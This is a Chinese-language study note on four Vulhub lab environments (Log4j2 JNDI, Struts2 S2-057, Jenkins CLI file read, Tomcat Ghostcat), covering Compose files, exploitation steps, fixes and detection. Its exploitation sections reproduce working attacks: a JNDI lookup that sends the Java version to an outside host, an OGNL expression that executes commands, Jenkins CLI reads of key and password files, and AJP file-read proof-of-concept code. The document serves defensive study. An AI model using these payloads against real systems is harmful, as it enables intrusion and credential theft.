# Vulhub 多阶段环境：前提、利用链与修复说明

本文整理 Vulhub 固定提交 `45b1db10b7d45f20013686aa8e5cdf03893eb72d` 中四个典型初始访问/多阶段漏洞环境：Log4j2 JNDI 注入（CVE-2021-44228）、Struts2 S2-057、Jenkins CLI 任意文件读取（CVE-2024-23897）和 Tomcat AJP 文件读取/包含（CVE-2020-1938）。只收录各环境上游的 README、`docker-compose.yml`、小型配置与脚本，原文在 `上游原文/vulhub/`，未改动，SHA-256 见 [校验清单](校验清单.sha256)。本库没有启动容器、运行 `poc.py` 或发起任何请求；下文“预期观察”来自上游 README 的描述与代码语义，不是本机结果。

## 环境共同前提与文件范围

| 环境（相对 `上游原文/vulhub/`） | 漏洞组件与版本 | 上游文件 | 未收录 |
| --- | --- | --- | --- |
| `log4j/CVE-2021-44228/` | Apache Solr 8.11.0（依赖 Log4j 2.14.1） | `README.md`、`README.zh-cn.md`、`docker-compose.yml` | `1.png`–`3.png` |
| `struts2/s2-057/` | Struts 2.3.34-showcase（Tomcat 镜像） | 两份 README、`docker-compose.yml`、`struts-actionchaining.xml` | `1.png`、`2.png` |
| `jenkins/CVE-2024-23897/` | Jenkins 2.441 | 两份 README、`docker-compose.yml` | `1.png`–`4.png` |
| `tomcat/CVE-2020-1938/` | Tomcat 9.0.30 | 两份 README、`docker-compose.yml`、`poc.py` | `1.png`、`2.png` |

- 四个环境都通过 `image:` 引用 Docker Hub 上的 `vulhub/*` 预构建镜像，仓库内没有对应 Dockerfile，镜像内容不随本库保存，也无法从提交哈希推导镜像摘要。复现前需自行拉取并核对镜像来源。
- 都需要可运行 Docker Engine 与 Compose 的主机；容器端口映射到宿主机全部网卡（`"8983:8983"` 这类写法未带 `127.0.0.1:` 前缀），实验机不应把这些端口发布到不受信网络。
- 上游启动命令均为 `docker compose up -d`（Compose v2 写法；旧版 `docker-compose` 同样可用），停止用 `docker compose down`。`down` 不会删除已拉取的镜像，需另行 `docker image rm vulhub/<镜像>:<标签>`。

## 1. Log4j2 JNDI 注入（CVE-2021-44228）

上游路径：`log4j/CVE-2021-44228/`。README 说明 Log4j2 2.0–2.14.1 在记录用户可控字符串时会解析 `${jndi:...}` 查找，触发 JNDI 请求，结合 LDAP/RMI 服务可远程加载代码（`README.zh-cn.md:5`、`README.md:5-7`）。环境选用 Apache Solr 8.11.0 是因为它依赖 Log4j 2.14.1 且 `action` 参数会进入日志（`README.zh-cn.md:13-17`）。

### Compose：服务与端口

来源：`log4j/CVE-2021-44228/docker-compose.yml:1-7`。

```yaml
version: '2'
services:
 solr:
   image: vulhub/solr:8.11.0
   ports:
    - "8983:8983"
    - "5005:5005"
```

- 第 1 行 `version: '2'` 是 Compose 文件格式版本（Compose v2 CLI 仍接受并给出弃用提示）；第 2-3 行定义一个名为 `solr` 的服务，容器名由 Compose 生成（默认 `<项目名>-solr-1`）。
- 第 4 行 `image: vulhub/solr:8.11.0`：镜像标签固定 Solr 版本 8.11.0，镜像由 Vulhub 构建并发布到 Docker Hub；上游未给出镜像 digest，本库也没有收录镜像。
- 第 5-7 行端口映射采用“宿主机:容器”短语法，默认绑定 `0.0.0.0`。`8983` 是 Solr HTTP 端口，管理 API、Core 管理页与漏洞触发参数都走它；`5005` 上游 README 未使用，Vulhub 的 Java 镜像通常在该端口起 JDWP 远程调试（以镜像实际启动参数为准），若开启则是比漏洞本身更直接的代码执行入口，实验时同样不要对外暴露。
- 容器内运行身份、JVM 版本与启动参数由镜像决定，compose 没有覆盖；上游 README 关于“JDK 版本低于 8u191 可经 LDAP/RMI 直接加载远程字节码”的说法因此以该镜像实际 JDK 为准，换用其他 Solr 镜像时这是第一个需要重新核对的前提。

### 利用链（上游 README 步骤）

来源：`log4j/CVE-2021-44228/README.zh-cn.md:19-53`。

```http
GET /solr/admin/cores?action=${jndi:ldap://${sys:java.version}.example.com} HTTP/1.1
Host: your-ip:8983
Accept-Encoding: gzip, deflate
Accept: */*
Accept-Language: en
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.69 Safari/537.36
Connection: close
```

- 用途：README 用这个请求演示最简验证。`action` 参数值包含 JNDI 查找表达式，Solr 记录请求日志时由 Log4j2 解析。`${sys:java.version}` 是 Log4j2 的 system 属性查找，会被替换成目标 JVM 版本，因此发往 `example.com` 的 LDAP 请求里会带上 Java 版本；README 第 27 行给出的 DNS 变体 `${jndi:dns://${sys:java.version}.example.com}` 不加端口直接发 DNS 查询，只验证“查找被触发”，不依赖 LDAP 服务。
- 线性链路：第 1 步，请求进入 `admin/cores` 且 `action` 被日志记录（前提：日志级别记录该参数、消息经过 Log4j2 lookup 替换，即 2.15.0 之前且未关闭 `formatMsgNoLookups` 等缓解）。第 2 步，`ldap://<主机>:<端口>/...` 指向攻击者控制的目录服务；若目标 JDK 允许远程代码库（README 称低于 8u191；对应属性 `com.sun.jndi.ldap.object.trustURLCodebase`，RMI 更早在 8u121 起默认关闭），LDAP 返回的 `javaCodeBase`/`javaFactory` 会让目标下载并执行类；新版本 JDK 默认禁止远程代码库，需要借助目标 classpath 上已有 gadget 的反序列化链（如 README 指向的 Java Chains 所做的事）。
- 预期观察：最简验证是 DNS/LDAP 服务端收到来自目标容器的查询并看到 Java 版本；进一步是 README 第 47-53 行用 Java Chains 生成 LDAP URL，命令设为 `touch /tmp/success`，成功后容器内出现 `/tmp/success`。目标侧可观察：Solr 日志中的 `${jndi:` 原文、`java` 进程发起的外连、临时文件创建。
- 影响：成功加载代码后以 Solr 进程身份执行任意命令（容器内通常为 root，取决于镜像）。JNDI 外连本身即使不 RCE 也构成出站请求与版本泄露。
- 上游没有清理文件或回滚环境的步骤。复现产生的 `/tmp/success` 留在容器内；停止环境用 `docker compose down`，该命令不保留容器内文件。

### 修复与缓解

- 升级 Log4j2：Apache Log4j 安全页（上游 README 第 9 行链接 <https://logging.apache.org/log4j/2.x/security.html>）给出的修复轨迹是 2.15.0 修复 CVE-2021-44228 的 JNDI 查找、2.16.0 默认禁用 JNDI 并修复 CVE-2021-45046、2.17.0 修复 CVE-2021-45105，2.17.1 修复 CVE-2021-44832；2.12.x 的 Java 7 分支对应 2.12.2 及以后。以 Apache 公告列出的版本为准。
- 不能立即升级时：移除 `JndiLookup` 类（官方早期缓解）、设置 `log4j2.formatMsgNoLookups=true`（2.10.0 起可用，2.15.0 之前有效）或限制 JNDI 协议与出站访问。对 Solr 这类应用，应限制 8983 管理接口的外部暴露。
- 检测：在 HTTP 参数中匹配 `${jndi:`、`${${lower:j}ndi:` 等混淆变体，配合容器/主机出站 LDAP(389/636)/RMI(1099) 与 DNS 异常查询。库内可参考 [SSRF 与出口控制](../../../Web安全/SSRF与出口控制/README.md) 与 [Suricata 流量检测](../../../检测响应/Suricata流量检测/README.md)。

## 2. Struts2 S2-057（CVE-2018-11776）

上游路径：`struts2/s2-057/`。README 给出的触发条件是：`alwaysSelectFullNamespace` 为 `true`，且 action 元素没有设置 `namespace` 属性或使用了通配符，此时 namespace 取自用户请求的 URI 并作为 OGNL 表达式求值（`README.zh-cn.md:3-8`）；影响版本为 Struts ≤ 2.3.34 与 ≤ 2.5.16（`README.zh-cn.md:10`，`README.md:3`）。

### Compose：镜像与挂载配置

来源：`struts2/s2-057/docker-compose.yml:1-8`。

```yaml
version: '2'
services:
 struts2:
   image: vulhub/struts2:2.3.34-showcase
   volumes:
    - ./struts-actionchaining.xml:/usr/local/tomcat/webapps/ROOT/WEB-INF/classes/struts-actionchaining.xml
   ports:
    - "8080:8080"
```

- 第 4 行镜像 `vulhub/struts2:2.3.34-showcase`：Struts 2.3.34 落在受影响版本内，镜像内是官方 showcase 示例应用，部署在 Tomcat 的 `webapps/ROOT`。showcase 默认开启 `alwaysSelectFullNamespace`，满足第一个条件。
- 第 5-6 行把仓库里的 `struts-actionchaining.xml` 绑定挂载覆盖容器内 `WEB-INF/classes/struts-actionchaining.xml`。这是“配置即漏洞前提”的示例：同名文件被替换成缺少 `namespace` 的 action 定义，满足第二个条件。挂载是只读来源的单文件绑定（未写 `:ro`，容器内可写；单个文件绑定挂载在宿主机文件被原子替换后可能仍指向旧 inode，这是非实验环境不推荐单文件挂载的原因）。
- 第 7-8 行把容器 8080 发布到宿主机所有网卡；容器内 Tomcat 监听 8080 提供 HTTP。上游 README 的访问路径带 `/struts2-showcase/` 上下文，而 volume 覆盖的是 `webapps/ROOT` 下的文件，说明镜像里 `struts2-showcase` 上下文同样由 ROOT 或同一套 showcase 提供，具体映射由镜像决定，上游未列 Dockerfile。

### 关键配置：无 namespace 的 redirectAction

来源：`struts2/s2-057/struts-actionchaining.xml:1-14`。

```xml
<?xml version="1.0" encoding="UTF-8" ?>
<!DOCTYPE struts PUBLIC
        "-//Apache Software Foundation//DTD Struts Configuration 2.3//EN"
        "http://struts.apache.org/dtds/struts-2.3.dtd">

<struts>
        <package name="actionchaining" extends="struts-default">
                <action name="actionChain1" class="org.apache.struts2.showcase.actionchaining.ActionChain1">
                    <result type="redirectAction">
                        <param name = "actionName">register2</param>
                    </result>
                </action>
        </package>
</struts>
```

- 第 1-4 行是 XML 声明与 Struts 2.3 DTD，DTD 只用于校验，Struts 解析时不联网取 DTD。
- 第 6-7 行 `<package name="actionchaining" extends="struts-default">` 未写 `namespace`，继承默认命名空间；第 8 行 `<action name="actionChain1" ...>` 同样没有 `namespace`，这是条件二的直接体现。
- 第 9-11 行 `<result type="redirectAction">` 表示动作完成后发送重定向到另一个 action，`<param name="actionName">register2</param>` 指定目标动作名。生成重定向 URL 时需要用当前 namespace 拼路径：默认 `alwaysSelectFullNamespace=true` 下，这个 namespace 来自请求 URI 中 action 名之前的部分。
- 第 12-14 行闭合标签。配置本身不含恶意内容，漏洞在于“用户可控的 namespace 字符串被当成 OGNL 表达式处理”。
- 若修复或加固：给 `<package>`/`<action>` 显式写 `namespace`，或关闭 `alwaysSelectFullNamespace`，或改用带 `namespace` 参数的 `redirectAction`；升级后在同样配置下 OGNL 不再被求值。

### 利用链（上游 README 步骤）

来源：`struts2/s2-057/README.zh-cn.md:29-50`。

```http
http://your-ip:8080/struts2-showcase/$%7B233*233%7D/actionChain1.action
```

```text
${
(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#ct=#request['struts.valueStack'].context).(#cr=#ct['com.opensymphony.xwork2.ActionContext.container']).(#ou=#cr.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ou.getExcludedPackageNames().clear()).(#ou.getExcludedClasses().clear()).(#ct.setMemberAccess(#dm)).(#a=@java.lang.Runtime@getRuntime().exec('id')).(@org.apache.commons.io.IOUtils@toString(#a.getInputStream()))}
```

- 第 1 段验证技巧：`$%7B233*233%7D` 是 URL 编码的 `${233*233}`，放在 action 名之前充当 namespace；README 称响应 `Location` 头里出现 `54289`，说明 namespace 被 OGNL 求值。
- 第 2 段是长表达式（上游 README 第 44-45 行，换行处在 `${` 之后），逐段含义：`#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS` 取默认成员访问权限；`#request['struts.valueStack'].context` 取值栈上下文与 OGNL 上下文；从 `ActionContext.container`（`com.opensymphony.xwork2.ActionContext.container`）通过 `getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)` 拿到 `OgnlUtil` 实例；清空其 `excludedPackageNames` 与 `excludedClasses` 黑名单（`clear()` 修改的是容器内共享实例的集合，因此已越过 Struts 的 OGNL 安全限制）；`#ct.setMemberAccess(#dm)` 开放成员访问；最后 `@java.lang.Runtime@getRuntime().exec('id')` 执行命令并用 `org.apache.commons.io.IOUtils.toString` 读取输出回显。表达式里带 `#request`，只有在请求线程赋值上下文的阶段求值才会成功。
- 预期观察：请求 URL 中未编码的 `$`、`{`、`}` 可能被客户端或代理先行编码；成功时响应为 302，`Location` 包含表达式结果（`54289` 或 `id` 的输出）；目标 Tomcat 上出现 `java` 进程派生的 `id` 子进程（若执行命令）。URL 路径中出现 `$`、`{`、`}`、`Runtime`、`getRuntime` 可作为检测特征，但需注意 URL 编码与混淆。
- 影响：以 Tomcat 进程身份远程执行命令；不需要认证。上游未给出清理步骤，无持久化写入；停机用 `docker compose down`。

### 修复与缓解

- 升级到 Struts 2.3.35 或 2.5.17（Apache S2-057 公告给出的修复版本，上游 README 第 14-15 行链接了该公告）。
- 应用侧：不使用 `alwaysSelectFullNamespace=true`；action 显式设置 `namespace`；`redirectAction` 使用固定 `namespace` 参数，不依赖请求 URI 推导。排查现有 `struts*.xml` 中缺少 `namespace` 的 `<package>`/`<action>` 与 `<result type="redirectAction">`。
- 检测与 WAF：对 URI 中的 OGNL 特征（`%{`、`${`、`(#`、`@java.lang.Runtime@`）做规则，同时注意 404/302 响应里 `Location` 含运算结果。方法层面可参考 [命令执行边界](../../../Web安全/命令执行边界/README.md) 与 [Sigma 规则](../../../检测响应/Sigma规则/README.md)。

## 3. Jenkins CLI 任意文件读取（CVE-2024-23897）

上游路径：`jenkins/CVE-2024-23897/`。README 说明 Jenkins 用 args4j 解析 CLI 参数，args4j 支持把参数中的 `@<文件路径>` 展开成文件内容，攻击者通过 CLI 让 Jenkins 读取服务器文件；影响 Jenkins 2.441 及更早版本（`README.zh-cn.md:5-7`、`README.md:7-9`）。这是四个环境里“多阶段”特征最完整的一个：文件读取本身就能拿到密钥与配置，再延伸为凭据解密与会话/管理权限。

### Compose：端口与运行参数

来源：`jenkins/CVE-2024-23897/docker-compose.yml:1-11`。

```yaml
version: '2.2'
services:
  jenkins:
    image: vulhub/jenkins:2.441
    ports:
      - "50000:50000"
      - "8080:8080"
      - "5005:5005"
    init: true
    environment:
      - DEBUG=1
```

- 第 1 行 `version: '2.2'`：2.2 格式允许在服务上使用 `init`、`environment` 等选项（与 2.x 其他小版本相比主要差在资源与网络写法，这里不依赖新语法）。
- 第 4 行镜像标签固定为 `vulhub/jenkins:2.441`，即受影响版本；镜像内置管理员 `admin`/`vulhub` 与允许匿名读取的设置（README 第 22、50 行）。
- 第 5-8 行端口：`50000` 是 Jenkins controller 的 inbound agent（JNLP）TCP 端口，与本次 CLI 利用无关，但暴露后可被用于 agent 连接；`8080` 是 Web UI、CLI over HTTP（`-http`）、`jnlpJars/jenkins-cli.jar` 下载与 `cli` WebSocket 端点，利用都走这里；`5005` 与 `DEBUG=1` 配套，Vulhub Java 镜像借此开启 JDWP 调试并等待/接受调试器连接，README 的利用步骤不使用它；携带 `DEBUG=1` 时不应把 5005 暴露到实验网络之外。
- 第 9 行 `init: true` 让 Docker 在容器 PID 1 运行最小 init（tini）转发信号、回收僵尸进程，避免 Jenkins 进程作为 PID 1 时 `docker stop` 需等待超时。
- 第 10-11 行环境变量 `DEBUG=1` 是镜像约定的调试开关（上游 compose 中没有注释说明其具体 JVM 参数，以镜像入口脚本为准）。
- 卷与持久化：compose 没有声明 volume，`JENKINS_HOME=/var/jenkins_home` 位于容器可写层，`docker compose down` 后数据丢失；因此每次重建都回到干净初始状态，适合重复实验。

### 利用链（上游 README 步骤）

来源：`jenkins/CVE-2024-23897/README.zh-cn.md:26-56`。

```text
java -jar jenkins-cli.jar -s http://localhost:8080/ -http help 1 "@/proc/self/environ"
java -jar jenkins-cli.jar -s http://localhost:8080/ -http help 1 "@/var/jenkins_home/secret.key"
java -jar jenkins-cli.jar -s http://localhost:8080/ -http help 1 "@/var/jenkins_home/secrets/master.key"
java -jar jenkins-cli.jar -s http://localhost:8080/ -http connect-node "@/etc/passwd"
```

- 客户端获取：README 第 26 行说明 `jenkins-cli.jar` 从目标 `http://localhost:8080/jnlpJars/jenkins-cli.jar` 下载；任何人在未认证下可取得该 jar，它只是官方 CLI 客户端，本身不是漏洞组件。
- 参数含义：`-s` 指定 Jenkins URL；`-http` 强制用 HTTP 而非默认的 WebSocket/SSH 传输；`help 1` 的 `1` 是随意填的命令名参数，用来让 args4j 把 `@文件` 展开后的文件内容当作参数值进入命令处理并触发错误回显；加引号是为了让本地 shell 不处理 `@` 与路径。
- 第 1 条：`@"/proc/self/environ"` 读取 Jenkins 进程环境变量（NUL 分隔），从错误/帮助输出中可得到 `JENKINS_HOME=/var/jenkins_home` 等路径，作为后续定位文件的前提。错误信息按行拆分，NUL 在 Java 字符串里表现为可见或不可见字符，README 截图显示可辨认。
- 第 2、3 条：读取 `/var/jenkins_home/secret.key` 与 `/var/jenkins_home/secrets/master.key`。`help` 命令对匿名用户只返回命令帮助与参数错误；args4j 把文件第一行作为该参数的值，报错时只回显前若干行（README 第 36 行写“匿名情况下只能通过命令行的报错读取文件的第一行”），所以 `secret.key` 只能读到首行，而 `master.key` 本身就是单行随机串，恰好可完整读出。
- 第 4 条：`connect-node "@/etc/passwd"` 换用另一个 CLI 命令，该命令读取后的内容会作为错误信息正文完整打印（README 第 50-54 行，依赖镜像开启的“匿名用户可读”权限），因此可读任意文本文件全文。默认从此处收益最大的是 `/etc/passwd`、`/var/jenkins_home/users/*/config.xml`、`/var/jenkins_home/credentials.xml`、`/var/jenkins_home/secrets/hudson.util.Secret` 等。
- 多阶段延伸（公开分析中的常见接续，上游 README 只演示到文件读取，没有给出以下步骤的脚本）：用 `secrets/master.key` 与 `secrets/hudson.util.Secret` 解密 `credentials.xml` 中保存的加密凭据；或用读到的 `users/<管理员>/config.xml`、`secrets/` 材料对登录流程做进一步攻击；取得管理员口令或会话后，经脚本控制台（`/script`）或安装插件执行 Groovy 即可达到远程代码执行。能否走通取决于实例配置的凭据、权限与插件，本库未验证，也不把它写成确定结果。
- 预期观察：目标 `java` 进程处理 `/cli?remoting=false` 请求；HTTP 响应/CLI 输出回显文件片段；Jenkins 访问日志出现构造的 CLI 请求。文件读取不落盘、不修改状态，只有在延伸阶段登录并执行脚本后才产生持久化改动。
- 上游没有清理步骤，因为读取阶段本身无状态。若在实验里继续做了密码重置或脚本执行，恢复到干净环境最直接的方式是 `docker compose down` 后重建（compose 未挂卷，数据位于容器层）。

### 修复与缓解

- Jenkins 安全公告 SECURITY-3314（上游 README 第 11 行链接）列出的修复版本为 **2.442** 与 LTS **2.426.3**，修复后 CLI 命令默认不再按 args4j 的 `@文件` 规则展开参数。
- 缓解：在“全局安全配置”中关闭“允许匿名读取（Allow anonymous read access）”，让未认证请求无法调用任何 CLI 命令；限制 8080 与 CLI 端口的来源；排查历史版本是否已被读取（检查 `java` 进程的 `cli` 请求与异常 args4j 报错日志）。
- 延伸风险：即使只读能力受限，`/proc/self/environ`、环境变量里的凭据与 `JENKINS_HOME` 路径也会泄露，因此不要把“只能读第一行”当作低风险。相关凭据管理与读取审计可参考 [Windows 日志分析](../../../检测响应/Windows日志分析/README.md)（Jenkins 运行 Linux 容器时对应主机审计规则可沿用库内 [Linux 审计日志](../../../Linux/审计日志/Linux审计规则与说明-Neo23x0/README.md) 一类实践）。

## 4. Tomcat AJP 文件包含（CVE-2020-1938，“Ghostcat”）

上游路径：`tomcat/CVE-2020-1938/`。README 说明 Tomcat AJP Connector 缺省配置下可被任意访问，攻击者构造 AJP 请求读取或包含 webapp 目录内任意文件；若应用有上传功能，配合文件包含可升级为远程代码执行（`README.zh-cn.md:5`、`README.md:7`）。环境为 Tomcat 9.0.30（`README.zh-cn.md:16`）。

### Compose：HTTP 与 AJP 端口

来源：`tomcat/CVE-2020-1938/docker-compose.yml:1-7`。

```yaml
version: '2'
services:
 tomcat:
   image: vulhub/tomcat:9.0.30
   ports:
    - "8080:8080"
    - "8009:8009"
```

- 第 4 行镜像 `vulhub/tomcat:9.0.30`：Tomcat 9.0.30 属于受影响版本。镜像内 `conf/server.xml` 没有为 AJP Connector 设置 `secret`，并把 AJP 监听从 `127.0.0.1` 改绑到所有地址；这两点由镜像决定，上游仓库未附该配置，本库也只保留其 README 的描述。
- 第 5-7 行：`8080` 是 HTTP Connector，用来访问默认页和确认服务启动；`8009` 是 AJP/1.3 Connector，也是漏洞入口。README 第 22 行说明启动后 8080 可看到默认页面，同时 8009 上的 AJP 协议也可访问。
- 两个端口都映射到宿主机所有网卡；AJP 协议不做 HTTP 语义校验，任何能连 8009 的主机都可发送构造包。README 给出的在线验证地址与 `xray`、`CNVD-2020-10487-Tomcat-Ajp-lfi` 工具（`README.zh-cn.md:26-35`）是外部链接，未收录。

### `poc.py` 关键片段注释

`poc.py` 共 303 行，是把 AJP13 协议请求打包、发送、解析响应的独立脚本。它只对 `target`（默认端口 `8009`）发一个包含三个 `javax.servlet.include.*` 请求属性的 Forward Request，再把响应体打印出来。本库只保存脚本，未运行。

来源：`tomcat/CVE-2020-1938/poc.py:290-303`。

```python
import argparse
parser = argparse.ArgumentParser()
parser.add_argument("target", type=str, help="Hostname or IP to attack")
parser.add_argument('-p', '--port', type=int, default=8009, help="AJP port to attack (default is 8009)")
parser.add_argument("-f", '--file', type=str, default='WEB-INF/web.xml', help="file path :(WEB-INF/web.xml)")
args = parser.parse_args()
t = Tomcat(args.target, args.port)
_,data = t.perform_request('/asdf',attributes=[
    {'name':'req_attribute','value':['javax.servlet.include.request_uri','/']},
    {'name':'req_attribute','value':['javax.servlet.include.path_info',args.file]},
    {'name':'req_attribute','value':['javax.servlet.include.servlet_path','/']},
    ])
print('----------------------------')
print("".join([d.data for d in data]))
```

- 第 1-5 行：`target` 位置参数为目标主机；`-p/--port` 默认 `8009`；`-f/--file` 默认 `WEB-INF/web.xml`，应是相对 webapp 根目录的路径（脚本不拼上下文路径；容器的默认 webapp 根即 `webapps/ROOT`，因此读取该应用的 `WEB-INF/web.xml`）。
- 第 6-8 行：建立到目标的 TCP 连接并调用 `perform_request`。第一个参数 `/asdf` 是请求 URI，值本身不重要（可为任意路径），真正决定被包含文件的是后三个请求属性。
- 第 9-13 行：三个属性依次为 `javax.servlet.include.request_uri=/`、`javax.servlet.include.path_info=<目标文件>`、`javax.servlet.include.servlet_path=/`。Tomcat 的 `DefaultServlet` 看到 `include.path_info` 时，会按 `servlet_path + path_info` 解析要读取的资源；由于是“包含”而不是直接请求，`WEB-INF` 与 `META-INF` 下的文件不受保护，因此能读出 `WEB-INF/web.xml` 与类文件。返回内容随代码围栏第 13-14 行（上游 `poc.py:302-303`）打印，`d.data` 来自响应体分片。
- 协议打包见 `poc.py:9-13`（`pack_string`：值为 `None` 时写 `-1` 表示 null 字符串，否则写 2 字节长度 + UTF-8 字节 + 结尾 `\0`）、`poc.py:122-125`（`AjpForwardRequest.serialize` 末尾：方向为 `SERVER_TO_CONTAINER` 时加头 `0x12 0x34` 与长度，`CONTAINER_TO_SERVER` 时加 `0x41 0x42`；`0x12 0x34` 正是 AJP13 中“发往容器”的魔数）、`poc.py:96-109`（`pack_attributes`：每个属性的代码为 `ATTRIBUTES.index(name)+1`，`req_attribute` 后跟名称与值两个字符串，列表以 `0xFF` 结束）。
- 兼容性：脚本来自 Python 2 时代。第 270 行在传入 `user` 与 `password` 时使用 `str.encode('base64')`，Python 3 已移除该编码，会抛 `LookupError: 'base64' is not a text encoding`；命令行入口不传这两个参数，所以默认路径不会走到这一行。`poc.py:5` 的 `from io import StringIO` 与第 128 行的字符串 `StringIO` 也是遗留写法，`parse()` 不在默认发送路径上。把它迁移到 Python 3 时这两处需要重写，不能在实验机上直接假定可运行。
- 预期观察：`poc.py` 输出 `Getting resource at ajp13://<target>:8009/asdf` 与分隔线，随后是所读文件内容（默认 `WEB-INF/web.xml` 的 XML 文本）。网络侧是到 8009 的 TCP 连接与 AJP 二进制数据，HTTP 8080 没有对应访问日志——这正是只监控 HTTP 端口会漏报的原因。
- 影响与清理：只读请求不修改状态；能读到的范围是 webapp 目录内文件（包括 `WEB-INF/classes` 下的源码/配置）。若结合上传，把含 JSP 代码的文件以任意后缀上传后，用 `path_info` 指向该上传文件可让 Tomcat 将其当 JSP 包含执行，才产生写操作与命令执行。上游无清理步骤；只读验证后 `docker compose down` 即可。

### 修复与缓解

- 升级到 Tomcat 9.0.31、8.5.51 或 7.0.100（Ghostcat 公告给出的修复版本；上游 README 第 5、9 行链接长亭公告）。从 9.0.31 起 AJP Connector 默认 `secretRequired="true"` 且默认只绑定 `127.0.0.1`，需要在 Connector 中显式配置共享 `secret` 并设置 `address` 才能对外提供 AJP。
- 不使用 AJP 时，删除或注释 `conf/server.xml` 中的 `<Connector port="8009" protocol="AJP/1.3" ... />`，并在主机防火墙封禁 8009。反向代理只需 HTTP 时不要把 AJP 暴露出去。
- 检测：对 8009 的非本机连接、AJP 请求中的 `javax.servlet.include.*` 属性做网络检测；主机侧关注 8009 的新建连接与 Tomcat 异常错误日志。库内 [Suricata 流量检测](../../../检测响应/Suricata流量检测/README.md) 与 [路径与文件包含](../../../Web安全/路径与文件包含/README.md) 可作为规则与边界说明的背景。

## 库内修复与机制资料

- 漏洞机制与命令执行边界：[Web 安全漏洞机制与输入边界](../../../Web安全/漏洞机制与输入边界/README.md)、[命令执行边界](../../../Web安全/命令执行边界/README.md)、[路径与文件包含](../../../Web安全/路径与文件包含/README.md)、[模板与反序列化](../../../Web安全/模板与反序列化/README.md)。
- 漏洞复盘与公告分析：[Tomcat 历史漏洞复盘](../Tomcat历史漏洞复盘/README.md)、[公开漏洞分析](../README.md)、[注入与执行边界公告分析](../安全研究公告/注入与执行边界/README.md)。
- 检测与响应：[Sigma 规则](../../../检测响应/Sigma规则/README.md)、[Suricata 流量检测](../../../检测响应/Suricata流量检测/README.md)、[Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md)、[YARA 文件规则](../../../检测响应/YARA文件规则/README.md)。

## 来源与整理说明

- 上游：Vulhub，发布者 phith0n（`LICENSE` 版权行 “Copyright (c) 2017-present phith0n, https://vulhub.org”），仓库 <https://github.com/vulhub/vulhub>，提交 `45b1db10b7d45f20013686aa8e5cdf03893eb72d`，MIT 许可，原文 `上游原文/vulhub/LICENSE`。取得日期 2026-12-20。
- 选定的 4 个环境、15 个文件与 SHA-256 见 [校验清单](校验清单.sha256)；未收录截图 PNG、其它环境目录、容器镜像与仓库根目录的 `environments.toml`。通用来源说明见 [初始访问与多阶段利用](../../../参考资料/来源说明/红队与对抗/初始访问与多阶段利用.md)。
- 本文的逐行注释与修复说明是自行补写的静态整理；上游 README 未写出的镜像内部细节（JDK 版本、`server.xml`、镜像 Dockerfile）已标注“以镜像为准”，没有当作已验证事实。修复版本信息来自各上游 README 引用的官方公告，本库未搭建环境复测。
